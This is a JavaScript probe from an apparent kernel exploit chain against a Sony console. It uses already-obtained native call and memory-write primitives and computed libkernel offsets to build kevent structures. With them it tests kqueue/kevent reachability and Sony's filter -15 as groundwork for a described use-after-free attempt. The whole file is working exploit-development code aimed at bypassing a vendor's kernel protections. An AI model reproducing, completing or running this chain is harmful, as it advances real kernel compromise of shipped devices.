// probe91 — kqueue/kevent reachability + Sony EVFILT -15 (`kq hrt`) attach/detach.
//
// Low risk: both timers are armed far in the future (99 s / 99000 ms) and are
// detached immediately, so the expiry task never runs. This only answers:
//   1. is the kqueue syscall allowed?
//   2. is kevent allowed?
//   3. does filter -15 (Sony "kq hrt") attach and detach?
//   4. does the stock EVFILT_TIMER (-7) control attach and detach?
// The UAF attempt (1 ms timer, expire, delete/close, reclaim) is a separate
// probe and must wait for this result.
//
// fd base is not stable, so kevent is attempted on fds 5..12. Only the real
// kqueue accepts it; the rest return EBADF/ENOTSUP harmlessly.
const P91_TS_SEC = 99; // attach rejects tv_sec >= 100
const P91_TIMER_MS = 99000;

function poc_run() {
  const t = native_context.targets;
  const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lk + rva;
  const CALL = {
    kqueue: S(0x1d2d0), // 362
    kevent: S(0x1b4b0), // 363
  };

  const timespec = malloc(16);
  write64(timespec, P91_TS_SEC);
  write64(timespec + 8, 0);

  const ch = (ident, filter, flags, fflags, data, udata) => {
    const p = malloc(0x20);
    write64(p, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
    return p;
  };

  const EV_ADD = 0x1;
  const EV_DELETE = 0x2;
  const hrtAdd = ch(0x4141, -15, EV_ADD, 0, timespec, 0);
  const hrtDel = ch(0x4141, -15, EV_DELETE, 0, 0, 0);
  const timerAdd = ch(0x4242, -7, EV_ADD, 0, P91_TIMER_MS, 0);
  const timerDel = ch(0x4242, -7, EV_DELETE, 0, 0, 0);

  const calls = [{ address: CALL.kqueue, args: [], tag: 'kq' }];
  for (let fd = 5; fd <= 12; fd++)
    calls.push({ address: CALL.kevent, args: [fd, hrtAdd, 1, 0, 0, 0], tag: 'ha' + fd });
  for (let fd = 5; fd <= 12; fd++)
    calls.push({ address: CALL.kevent, args: [fd, hrtDel, 1, 0, 0, 0], tag: 'hd' + fd });
  for (let fd = 5; fd <= 12; fd++)
    calls.push({ address: CALL.kevent, args: [fd, timerAdd, 1, 0, 0, 0], tag: 'ta' + fd });
  for (let fd = 5; fd <= 12; fd++)
    calls.push({ address: CALL.kevent, args: [fd, timerDel, 1, 0, 0, 0], tag: 'td' + fd });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
